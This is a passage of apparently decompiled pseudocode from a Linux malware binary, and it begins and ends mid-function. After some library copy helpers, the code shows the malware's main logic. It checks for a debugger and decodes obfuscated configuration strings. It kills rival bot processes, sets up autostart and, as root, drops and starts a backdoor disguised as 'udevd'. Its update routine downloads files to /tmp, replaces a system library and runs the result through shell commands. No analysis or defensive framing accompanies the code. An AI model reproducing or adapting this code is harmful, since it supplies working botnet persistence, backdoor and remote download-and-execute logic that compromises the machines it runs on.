   std::allocator<CThreadHttpGet*> > > std::__copy_normal<true,
   true>::copy_n<__gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >
   >(__gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >) */

__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>> *
std::__copy_normal<true,true>::
copy_n<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
          (__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
           *param_1)

{
  CThreadHttpGet **ppCVar1;
  CThreadHttpGet **ppCVar2;
  undefined4 *puVar3;
  CThreadHttpGet **local_14;
  
  puVar3 = (undefined4 *)
           __gnu_cxx::
           __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
           ::base((__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
                   *)&stack0x00000010);
  ppCVar1 = (CThreadHttpGet **)*puVar3;
  puVar3 = (undefined4 *)
           __gnu_cxx::
           __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
           ::base((__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
                   *)&stack0x0000000c);
  ppCVar2 = (CThreadHttpGet **)*puVar3;
  puVar3 = (undefined4 *)
           __gnu_cxx::
           __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
           ::base((__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>
                   *)&stack0x00000008);
  local_14 = __copy_aux<CThreadHttpGet**,CThreadHttpGet**>
                       ((CThreadHttpGet **)*puVar3,ppCVar2,ppCVar1);
  __gnu_cxx::
  __normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>::
  __normal_iterator(param_1,&local_14);
  return param_1;
}

// ---- copy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>> @ 08050368 ----

/* __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > > std::copy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > > >(__gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >) */

undefined4 *
std::
copy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
          (undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_20 [4];
  undefined1 local_e;
  undefined1 local_d;
  
  local_e = 1;
  local_d = 1;
  __copy_normal<true,true>::
  copy_n<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
            (local_20,param_2,param_3,param_4);
  *param_1 = local_20[0];
  return param_1;
}

// ---- __uninitialized_copy_aux<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>> @ 080504b8 ----

/* __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >
   std::__uninitialized_copy_aux<__gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > > >(__gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >, __true_type) */

undefined4 *
std::
__uninitialized_copy_aux<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
          (undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_10;
  
  copy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
            (&local_10,param_2,param_3,param_4);
  *param_1 = local_10;
  return param_1;
}

// ---- uninitialized_copy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>> @ 080504ec ----

/* __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >
   std::uninitialized_copy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > > >(__gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >) */

undefined4 *
std::
uninitialized_copy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
          (undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_20 [5];
  
  __uninitialized_copy_aux<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
            (local_20,param_2,param_3,param_4);
  *param_1 = local_20[0];
  return param_1;
}

// ---- __uninitialized_copy_a<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,CThreadHttpGet*> @ 08050530 ----

/* __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >
   std::__uninitialized_copy_a<__gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >,
   CThreadHttpGet*>(__gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, __gnu_cxx::__normal_iterator<CThreadHttpGet**,
   std::vector<CThreadHttpGet*, std::allocator<CThreadHttpGet*> > >,
   __gnu_cxx::__normal_iterator<CThreadHttpGet**, std::vector<CThreadHttpGet*,
   std::allocator<CThreadHttpGet*> > >, std::allocator<CThreadHttpGet*>) */

undefined4 *
std::
__uninitialized_copy_a<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,CThreadHttpGet*>
          (undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_10;
  
  uninitialized_copy<__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>,__gnu_cxx::__normal_iterator<CThreadHttpGet**,std::vector<CThreadHttpGet*,std::allocator<CThreadHttpGet*>>>>
            (&local_10,param_2,param_3,param_4);
  *param_1 = local_10;
  return param_1;
}

// ---- Initialize @ 080556f8 ----

/* CDNSCache::Initialize(int) */

void __thiscall CDNSCache::Initialize(CDNSCache *this,int param_1)

{
  int iVar1;
  char local_128 [256];
  uint local_28;
  in_addr_t local_24;
  in_addr_t local_20;
  in_addr_t local_1c;
  FILE *local_18;
  int local_14;
  char *local_10;
  char *local_c;
  int local_8;
  
  *(int *)(this + 0x40) = param_1;
  for (local_14 = 0; local_14 < 2; local_14 = local_14 + 1) {
    local_28 = 0;
    std::vector<unsigned_int,std::allocator<unsigned_int>>::push_back
              ((vector<unsigned_int,std::allocator<unsigned_int>> *)(this + 4),&local_28);
  }
  local_18 = fopen("/etc/resolv.conf","r");
  if (local_18 != (FILE *)0x0) {
    while (iVar1 = feof(local_18), iVar1 == 0) {
      memcpy(local_128,Initialize(int)::C_56,0x100);
      fgets(local_128,0xff,local_18);
      local_10 = strstr(local_128,"nameserver");
      if ((local_10 != (char *)0x0) &&
         (local_c = (char *)GetFirstNumPos(this,local_10), local_c != (char *)0x0)) {
        for (local_8 = 0; local_8 < 2; local_8 = local_8 + 1) {
          local_24 = inet_addr(local_c);
          std::vector<unsigned_int,std::allocator<unsigned_int>>::push_back
                    ((vector<unsigned_int,std::allocator<unsigned_int>> *)(this + 4),&local_24);
        }
      }
    }
    fclose(local_18);
  }
  local_20 = inet_addr("8.8.8.8");
  std::vector<unsigned_int,std::allocator<unsigned_int>>::push_back
            ((vector<unsigned_int,std::allocator<unsigned_int>> *)(this + 4),&local_20);
  local_1c = inet_addr("8.8.4.4");
  std::vector<unsigned_int,std::allocator<unsigned_int>>::push_back
            ((vector<unsigned_int,std::allocator<unsigned_int>> *)(this + 4),&local_1c);
  return;
}

// ---- KillHandler @ 08061c24 ----

/* KillHandler(int) */

void KillHandler(int param_1)

{
  CManager::CloseAllSockets(g_pManager,true);
  exit(0);
}

// ---- MainBeikong @ 080623f2 ----
/* MainBeikong() */

void MainBeikong(void)

{
  bool bVar1;
  char cVar2;
  int iVar3;
  char *pcVar4;
  CSysTool local_14 [4];
  CSysTool local_10 [4];
  CSysTool local_c [4];
  
  iVar3 = daemon(1,0);
  if (-1 < iVar3) {
    CSysTool::KillChaos();
    pcVar4 = (char *)std::string::c_str((string *)&g_strML);
    CSysTool::KillPid(pcVar4);
    CSysTool::KillPid("/tmp/bill.lock");
    CFileOp::RemoveFile("/tmp/bill.lock");
    cVar2 = CSysTool::KillGatesIfExist();
    if (cVar2 != '\x01') {
      _SUB_00000000 = 0;
    }
    if (g_iIsService == 1) {
      pcVar4 = (char *)std::string::c_str((string *)&g_strSN);
      CUtility::SetAutoStart(pcVar4,0x61);
    }
    if ((g_iDoBackdoor == '\x01') && (cVar2 = CUtility::IsRoot(), cVar2 == '\x01')) {
      bVar1 = true;
    }
    else {
      bVar1 = false;
    }
    if (bVar1) {
      pcVar4 = (char *)std::string::c_str((string *)&g_strBDG);
      CSysTool::GetBackDoorLockFile(local_10,pcVar4);
                    /* try { // try from 080624e7 to 0806250b has its CatchHandler @ 080625ee */
      pcVar4 = (char *)std::string::c_str((string *)local_10);
      CSysTool::KillPid(pcVar4);
      CSysTool::GetBackDoorLockFile(local_c,"udevd");
                    /* try { // try from 0806251a to 0806251e has its CatchHandler @ 08062524 */
      std::string::operator=((string *)local_10,(string *)local_c);
                    /* try { // try from 08062548 to 080625a2 has its CatchHandler @ 080625ee */
      std::string::~string((string *)local_c);
      pcVar4 = (char *)std::string::c_str((string *)local_10);
      CSysTool::KillPid(pcVar4);
      pcVar4 = (char *)std::string::c_str((string *)local_10);
      CFileOp::RemoveFile(pcVar4);
      pcVar4 = (char *)std::string::c_str((string *)&g_strBDG);
      CSysTool::GetBackDoorFile(local_14,pcVar4);
                    /* try { // try from 080625ad to 080625bd has its CatchHandler @ 080625c3 */
      pcVar4 = (char *)std::string::c_str((string *)local_14);
      CSysTool::ReleaseAndStartGates(pcVar4);
                    /* try { // try from 080625e4 to 080625e8 has its CatchHandler @ 080625ee */
      std::string::~string((string *)local_14);
      std::string::~string((string *)local_10);
    }
    cVar2 = CUtility::IsRoot();
    if (cVar2 == '\0') {
      CFileOp::RemoveFile("/tmp/notify.file");
    }
    else {
      CSysTool::SetBeikongPathfile();
      pcVar4 = (char *)std::string::c_str((string *)&g_strMonitorFile);
      CSysTool::ReleaseAndStartGates(pcVar4);
    }
    MainProcess();
    return;
  }
  return;
}

// ---- main @ 08062666 ----
undefined4 main(int param_1,char **param_2)

{
  char cVar1;
  char *pcVar2;
  int iVar3;
  CUtility local_24 [4];
  string local_20 [4];
  string local_1c [4];
  string local_18 [4];
  string local_14 [4];
  string local_10 [4];
  string local_c [4];
  
  CSysTool::CloseAllFileDescs();
  CSysTool::Ower6msf();
  std::string::string(local_20);
                    /* try { // try from 080626a3 to 080626eb has its CatchHandler @ 08062969 */
  CUtility::GetModuleFullPath(local_20);
  pcVar2 = (char *)std::string::c_str(local_20);
  iVar3 = CFileOp::GetTgtFileSize(pcVar2);
  if (iVar3 != g_iFileSize) {
    _SUB_00000000 = 0;
  }
  CUtility::GetParentPath(local_24);
                    /* try { // try from 080626f6 to 0806272e has its CatchHandler @ 0806293e */
  pcVar2 = (char *)std::string::c_str((string *)local_24);
  pcVar2 = strstr(pcVar2,"gdb");
  if (pcVar2 != (char *)0x0) {
    _SUB_00000000 = 0;
  }
  HGrd9();
                    /* try { // try from 0806273e to 08062742 has its CatchHandler @ 08062748 */
  std::string::operator=((string *)&g_strSN,local_1c);
                    /* try { // try from 0806276c to 0806277f has its CatchHandler @ 0806293e */
  std::string::~string(local_1c);
  Mndyuf();
                    /* try { // try from 0806278f to 08062793 has its CatchHandler @ 08062799 */
  std::string::operator=((string *)&g_strBDSN,local_18);
                    /* try { // try from 080627bd to 080627d0 has its CatchHandler @ 0806293e */
  std::string::~string(local_18);
  BGtd98();
                    /* try { // try from 080627e0 to 080627e4 has its CatchHandler @ 080627ea */
  std::string::operator=((string *)&g_strBDG,local_14);
                    /* try { // try from 0806280e to 08062821 has its CatchHandler @ 0806293e */
  std::string::~string(local_14);
  Osdku6();
                    /* try { // try from 08062831 to 08062835 has its CatchHandler @ 0806283b */
  std::string::operator=((string *)&g_strML,local_10);
                    /* try { // try from 0806285f to 08062872 has its CatchHandler @ 0806293e */
  std::string::~string(local_10);
  wer54();
                    /* try { // try from 08062882 to 08062886 has its CatchHandler @ 0806288c */
  std::string::operator=((string *)&g_strGL,local_c);
                    /* try { // try from 080628b0 to 08062931 has its CatchHandler @ 0806293e */
  std::string::~string(local_c);
  CSysTool::CheckGatesType();
  CSysTool::Ikdfu94();
  cVar1 = CSysTool::IsUpdateTemporary();
  if (cVar1 == '\0') {
    if (g_iGatesType == 1) {
      MainBeikong();
    }
    else if (g_iGatesType < 2) {
      if (g_iGatesType == 0) {
        MainMonitor();
      }
    }
    else if (g_iGatesType == 2) {
      MainBackdoor();
    }
    else if (g_iGatesType == 3) {
      MainSystool(param_1,param_2);
    }
  }
  else {
    CSysTool::DoUpdate(param_1,param_2);
  }
                    /* try { // try from 0806295f to 08062963 has its CatchHandler @ 08062969 */
  std::string::~string((string *)local_24);
  std::string::~string(local_20);
  return 0;
}

// ---- GetLocalIpByGoogle @ 08063d90 ----

/* CManager::GetLocalIpByGoogle() */

CManager * __thiscall CManager::GetLocalIpByGoogle(CManager *this)

{
  int local_1c;
  allocator<char> local_16;
  allocator<char> local_15;
  int local_14;
  int local_10;
  uint local_c;
  
  local_1c = 0;
  local_10 = CNetBase::CreateSocket(6);
  if (local_10 < 1) {
    std::allocator<char>::allocator();
                    /* try { // try from 08063dd3 to 08063dd7 has its CatchHandler @ 08063ddd */
    std::string::string((string *)this,"",&local_16);
    std::allocator<char>::~allocator(&local_16);
  }
  else {
    local_14 = CNetBase::Connect(&local_1c,local_10,"8.8.8.8",0x35,0x9c4);
    if (local_14 == 0) {
      local_c = CNetBase::GetSockName(local_10);
      CNetBase::Close(local_10);
      CUtility::IP2String((CUtility *)this,local_c);
    }
    else {
      CNetBase::Close(local_10);
      std::allocator<char>::allocator();
                    /* try { // try from 08063e68 to 08063e6c has its CatchHandler @ 08063e72 */
      std::string::string((string *)this,"",&local_15);
      std::allocator<char>::~allocator(&local_15);
    }
  }
  return this;
}

// ---- CloseAllSockets @ 0806461a ----

/* CManager::CloseAllSockets(bool) */

void __thiscall CManager::CloseAllSockets(CManager *this,bool param_1)

{
  char cVar1;
  undefined4 *puVar2;
  undefined4 local_20;
  undefined4 local_1c;
  char local_18;
  undefined4 local_c;
  undefined4 local_8;
  
  local_18 = param_1;
  CNetBase::Close(*(int *)(this + 0x374));
  CNetBase::Close(*(int *)(this + 0x3fc));
  if (local_18 != '\x01') {
    CThreadMutex::Lock((CThreadMutex *)(this + 0x378));
  }
  std::set<void*,std::less<void*>,std::allocator<void*>>::begin
            ((set<void*,std::less<void*>,std::allocator<void*>> *)&local_1c);
  local_c = local_1c;
  while( true ) {
    std::set<void*,std::less<void*>,std::allocator<void*>>::end
              ((set<void*,std::less<void*>,std::allocator<void*>> *)&local_20);
    local_8 = local_20;
    cVar1 = std::_Rb_tree_const_iterator<void*>::operator!=
                      ((_Rb_tree_const_iterator<void*> *)&local_c,
                       (_Rb_tree_const_iterator *)&local_8);
    if (cVar1 == '\0') break;
    if (g_iGatsIsFx == 1) {
      puVar2 = (undefined4 *)
               std::_Rb_tree_const_iterator<void*>::operator*
                         ((_Rb_tree_const_iterator<void*> *)&local_c);
      CThreadFXConnection::CloseSocket((CThreadFXConnection *)*puVar2);
    }
    else {
      puVar2 = (undefined4 *)
               std::_Rb_tree_const_iterator<void*>::operator*
                         ((_Rb_tree_const_iterator<void*> *)&local_c);
      CThreadConnection::CloseSocket((CThreadConnection *)*puVar2);
    }
    std::_Rb_tree_const_iterator<void*>::operator++((_Rb_tree_const_iterator<void*> *)&local_c);
  }
  if (local_18 != '\x01') {
    CThreadMutex::Unlock((CThreadMutex *)(this + 0x378));
  }
  return;
}

// ---- StopAllConnects @ 0806473c ----

/* CManager::StopAllConnects() */

void __thiscall CManager::StopAllConnects(CManager *this)

{
  char cVar1;
  undefined4 *puVar2;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  CAutoLock local_14 [8];
  undefined4 local_c;
  
  CNetBase::Close(*(int *)(this + 0x374));
  CNetBase::Close(*(int *)(this + 0x3fc));
  CAutoLock::CAutoLock(local_14,(CThreadMutex *)(this + 0x378),true);
  std::set<void*,std::less<void*>,std::allocator<void*>>::begin
            ((set<void*,std::less<void*>,std::allocator<void*>> *)&local_1c);
  local_18 = local_1c;
  while( true ) {
    std::set<void*,std::less<void*>,std::allocator<void*>>::end
              ((set<void*,std::less<void*>,std::allocator<void*>> *)&local_20);
    local_c = local_20;
    cVar1 = std::_Rb_tree_const_iterator<void*>::operator!=
                      ((_Rb_tree_const_iterator<void*> *)&local_18,
                       (_Rb_tree_const_iterator *)&local_c);
    if (cVar1 == '\0') break;
    if (g_iGatsIsFx == 1) {
      puVar2 = (undefined4 *)
               std::_Rb_tree_const_iterator<void*>::operator*
                         ((_Rb_tree_const_iterator<void*> *)&local_18);
                    /* try { // try from 080647c6 to 080647f8 has its CatchHandler @ 08064837 */
      CThreadFXConnection::CloseSocket((CThreadFXConnection *)*puVar2);
    }
    else {
      puVar2 = (undefined4 *)
               std::_Rb_tree_const_iterator<void*>::operator*
                         ((_Rb_tree_const_iterator<void*> *)&local_18);
      CThreadConnection::CloseSocket((CThreadConnection *)*puVar2);
    }
    std::_Rb_tree_const_iterator<void*>::operator++((_Rb_tree_const_iterator<void*> *)&local_18);
  }
  CAutoLock::~CAutoLock(local_14);
  return;
}

// ---- UpdateProcess @ 08064e18 ----

/* CManager::UpdateProcess(CUpdateGates&) */

void __thiscall CManager::UpdateProcess(CManager *this,CUpdateGates *param_1)

{
  char cVar1;
  uint __seed;
  char *pcVar2;
  int iVar3;
  string *psVar4;
  char *pcVar5;
  undefined4 uVar6;
  byte *pbVar7;
  byte *pbVar8;
  bool bVar9;
  bool bVar10;
  char local_538 [1024];
  char local_138 [256];
  string local_38 [4];
  string local_34 [4];
  string local_30 [4];
  CUtility local_2c [12];
  CUtility local_20 [4];
  CSysTool local_1c [4];
  string local_18 [7];
  char local_11;
  
  this[0x3a8] = (CManager)0x1;
  this[0x365] = (CManager)0x1;
  std::string::string(local_18);
  local_11 = '\x01';
  iVar3 = *(int *)(param_1 + 4);
  if (iVar3 == 4) {
    pcVar2 = (char *)std::string::c_str((string *)(param_1 + 0x18));
    CUtility::GetFileA(local_18,pcVar2,'/');
  }
  else if (iVar3 < 5) {
    if (iVar3 != 1) {
LAB_08064ee2:
      this[0x3a8] = (CManager)0x0;
      goto LAB_08065659;
    }
                    /* try { // try from 08064e94 to 08064fcf has its CatchHandler @ 0806562a */
    std::string::operator=(local_18,"Alib");
  }
  else if (iVar3 == 5) {
    local_11 = '\0';
  }
  else {
    if (iVar3 != 6) goto LAB_08064ee2;
    std::string::operator=(local_18,(string *)(param_1 + 0x18));
  }
  memcpy(local_138,UpdateProcess(CUpdateGates&)::C_1254,0x100);
  __seed = CUtility::GetTickCount();
  srandom(__seed);
  rand();
  sprintf(local_138,"/tmp/%d");
  if (local_11 != '\0') {
    pcVar2 = (char *)std::string::c_str(local_18);
    cVar1 = DownloadFile(this,pcVar2,local_138,param_1);
    if (cVar1 != '\x01') {
      CFileOp::RemoveFile(local_138);
      this[0x3a8] = (CManager)0x0;
      this[0x365] = (CManager)0x4;
      goto LAB_08065659;
    }
  }
  this[0x365] = (CManager)0x3;
  memcpy(local_538,UpdateProcess(CUpdateGates&)::C_1256,0x400);
  CSysTool::GetUpdateTemporary(local_1c);
                    /* try { // try from 08064fda to 08064fde has its CatchHandler @ 080655f6 */
  CUtility::GetCurrentPathFile(local_20);
  if (*(int *)(param_1 + 4) == 4) {
                    /* try { // try from 08064ffb to 080651a9 has its CatchHandler @ 080655b5 */
    pcVar2 = (char *)std::string::c_str((string *)(param_1 + 0x18));
    cVar1 = CFileOp::RemoveFile(pcVar2);
    if (cVar1 != '\x01') {
      pcVar2 = (char *)std::string::c_str((string *)(param_1 + 0x18));
      cVar1 = CFileOp::FileExists(pcVar2);
      if (cVar1 != '\0') {
        this[0x365] = (CManager)0x4;
      }
    }
    pcVar2 = (char *)std::string::c_str((string *)(param_1 + 0x18));
    cVar1 = CFileOp::M0veFile(local_138,pcVar2);
    if (cVar1 != '\x01') {
      this[0x365] = (CManager)0x4;
    }
    iVar3 = std::string::compare((string *)(param_1 + 0x1c),"1");
    if ((iVar3 == 0) && (this[0x365] != (CManager)0x4)) {
      bVar9 = true;
    }
    else {
      bVar9 = false;
    }
    if (bVar9) {
      pcVar2 = (char *)std::string::c_str((string *)(param_1 + 0x18));
      CSysTool::RunLinuxShell(pcVar2);
    }
LAB_0806559f:
    this[0x3a8] = (CManager)0x0;
  }
  else {
    if (*(int *)(param_1 + 4) == 1) {
      if (*(int *)(param_1 + 4) == 1) {
        CFileOp::RemoveFile("/usr/lib/libamplify.so");
        CFileOp::M0veFile(local_138,"/usr/lib/libamplify.so");
      }
      CUtility::Sleep(1000);
      CAmpResource::ReinitReadResource((CAmpResource *)&g_AmpResource,"/usr/lib/libamplify.so");
      goto LAB_0806559f;
    }
    if (*(int *)(param_1 + 4) != 5) {
      if (*(int *)(param_1 + 4) == 6) {
                    /* try { // try from 080653d8 to 08065591 has its CatchHandler @ 080655b5 */
        pcVar2 = (char *)std::string::c_str((string *)local_1c);
        CFileOp::RemoveFile(pcVar2);
        pcVar2 = (char *)std::string::c_str((string *)local_1c);
        CFileOp::M0veFile(local_138,pcVar2);
        pcVar2 = (char *)std::string::c_str((string *)local_1c);
        CFileOp::ChmodFile(pcVar2);
        pbVar7 = (byte *)std::string::c_str((string *)(param_1 + 0x1c));
        bVar9 = (undefined1 *)0xffffffef < &stack0xfffffa74;
        bVar10 = &stack0x00000000 == (undefined1 *)0x57c;
        iVar3 = 2;
        pbVar8 = &DAT_081013f5;
        do {
          if (iVar3 == 0) break;
          iVar3 = iVar3 + -1;
          bVar9 = *pbVar8 < *pbVar7;
          bVar10 = *pbVar8 == *pbVar7;
          pbVar8 = pbVar8 + 1;
          pbVar7 = pbVar7 + 1;
        } while (bVar10);
        if ((!bVar9 && !bVar10) == bVar9) {
          std::string::c_str((string *)local_20);
          uVar6 = std::string::c_str((string *)local_1c);
          sprintf(local_538,"%s %d %s",uVar6,6);
          CSysTool::DoSystemCmd(local_538);
          CUtility::Sleep(1000);
          exit(0);
        }
        CUtility::IntEn((uint)g_uHiddenPt);
        std::string::c_str((string *)&g_Iud76);
        std::string::c_str((string *)local_20);
        uVar6 = std::string::c_str((string *)local_1c);
        sprintf(local_538,"%s %d %s %s %d",uVar6,6);
        CSysTool::DoSystemCmd(local_538);
        CUtility::Sleep(1000);
        exit(0);
      }
      goto LAB_0806559f;
    }
    pcVar2 = (char *)std::string::c_str((string *)(param_1 + 0x18));
    CUtility::Split(local_2c,pcVar2,',');
    iVar3 = std::vector<std::string,std::allocator<std::string>>::size();
    if (iVar3 == 3) {
      psVar4 = (string *)
               std::vector<std::string,std::allocator<std::string>>::operator[]
                         ((vector<std::string,std::allocator<std::string>> *)local_2c,2);
                    /* try { // try from 080651cb to 080651cf has its CatchHandler @ 0806538d */
      std::string::string(local_30,psVar4);
                    /* try { // try from 080651da to 080651de has its CatchHandler @ 0806536a */
      std::string::string(local_34);
                    /* try { // try from 080651e9 to 0806527a has its CatchHandler @ 08065347 */
      CUtility::GetModuleFullPath(local_34);
      pcVar2 = (char *)std::string::c_str((string *)local_1c);
      CFileOp::RemoveFile(pcVar2);
      pcVar2 = (char *)std::string::c_str((string *)local_1c);
      pcVar5 = (char *)std::string::c_str(local_34);
      CFileOp::C0pyFile(pcVar5,pcVar2);
      pcVar2 = (char *)std::string::c_str((string *)local_1c);
      CFileOp::ChmodFile(pcVar2);
      psVar4 = (string *)
               std::vector<std::string,std::allocator<std::string>>::operator[]
                         ((vector<std::string,std::allocator<std::string>> *)local_2c,1);
      std::string::string(local_38,psVar4);
                    /* try { // try from 08065285 to 08065316 has its CatchHandler @ 08065324 */
      std::string::c_str(local_30);
      std::string::c_str(local_38);
      std::string::c_str((string *)local_20);
      uVar6 = std::string::c_str((string *)local_1c);
      sprintf(local_538,"%s %d %s %s %s",uVar6,5);
      CSysTool::DoSystemCmd(local_538);
      CUtility::Sleep(1000);
      exit(0);
    }
    this[0x3a8] = (CManager)0x0;
    std::vector<std::string,std::allocator<std::string>>::~vector
              ((vector<std::string,std::allocator<std::string>> *)local_2c);
  }
                    /* try { // try from 080655df to 080655e3 has its CatchHandler @ 080655f6 */
  std::string::~string((string *)local_20);
                    /* try { // try from 08065620 to 08065624 has its CatchHandler @ 0806562a */
  std::string::~string((string *)local_1c);
LAB_08065659:
  std::string::~string(local_18);
  return;
}

// ---- GetConnTgts @ 08067042 ----

/* CManager::GetConnTgts() */

vector<std::pair<unsigned_int,unsigned_short>,std::allocator<std::pair<unsigned_int,unsigned_short>>>
* CManager::GetConnTgts(void)

{
  char cVar1;
  undefined4 *puVar2;
  in_addr_t iVar3;
